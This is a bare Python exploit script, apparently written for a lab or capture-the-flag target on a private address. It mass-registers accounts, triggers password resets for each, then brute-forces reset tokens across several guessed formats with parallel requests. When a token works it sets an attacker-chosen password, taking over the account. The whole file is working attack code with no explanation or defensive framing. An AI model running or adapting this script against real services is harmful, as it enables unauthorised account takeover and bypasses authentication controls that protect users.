import json,urllib.request,urllib.parse,random,string,sys,time
from concurrent.futures import ThreadPoolExecutor
B='http://10.100.0.36:30008'; PW='Passw0rd!123'; NEW='Pwn3d!Birthday42'
N=int(sys.argv[1]) if len(sys.argv)>1 else 800
def post(p,d,t=20):
    r=urllib.request.Request(B+p,json.dumps(d).encode(),{'Content-Type':'application/json'})
    try:
        o=urllib.request.urlopen(r,timeout=t); return o.status,o.read().decode()
    except urllib.error.HTTPError as e: return e.code,e.read().decode()
    except Exception: return 0,'ERR'
t0=time.time()
def reg(i): return post('/register',{'email':f'bd{i}@bt.local','password':PW})
with ThreadPoolExecutor(max_workers=6) as ex: list(ex.map(reg,range(N)))
print('registered %d in %.1fs'%(N,time.time()-t0),flush=True)
t0=time.time()
def rr(i): return post('/auth/request-reset',{'email':f'bd{i}@bt.local'})
with ThreadPoolExecutor(max_workers=6) as ex: list(ex.map(rr,range(N)))
print('reset-requested %d in %.1fs'%(N,time.time()-t0),flush=True)
hexd='0123456789abcdef'; b36=string.digits+string.ascii_lowercase
spaces=[('6digit-pad',lambda: '%06d'%random.randrange(10**6)),
        ('6digit',   lambda: str(random.randrange(10**5,10**6))),
        ('4hex',     lambda: ''.join(random.choice(hexd) for _ in range(4))),
        ('5hex',     lambda: ''.join(random.choice(hexd) for _ in range(5))),
        ('6hex',     lambda: ''.join(random.choice(hexd) for _ in range(6))),
        ('8hex',     lambda: ''.join(random.choice(hexd) for _ in range(8))),
        ('4b36',     lambda: ''.join(random.choice(b36) for _ in range(4))),
        ('5b36',     lambda: ''.join(random.choice(b36) for _ in range(5))),
        ('6b36',     lambda: ''.join(random.choice(b36) for _ in range(6))),
        ('4digit',   lambda: '%04d'%random.randrange(10**4)),
        ('5digit',   lambda: '%05d'%random.randrange(10**5))]
found=[]
def tryt(tok):
    if found: return
    st,bb=post('/auth/reset?resetToken='+urllib.parse.quote(tok,safe=''),{'password':NEW})
    if st==200 or (bb!='ERR' and 'invalid token' not in bb and 'token required' not in bb):
        found.append((tok,st,bb)); print('>>> HIT',tok,st,bb,flush=True)
for name,gen in spaces:
    K=4000
    cands=list({gen() for _ in range(K)})
    t0=time.time()
    with ThreadPoolExecutor(max_workers=8) as ex: list(ex.map(tryt,cands))
    print('space %-10s tried %d in %.0fs  found=%s'%(name,len(cands),time.time()-t0,found),flush=True)
    if found: break
print('DONE',found,flush=True)
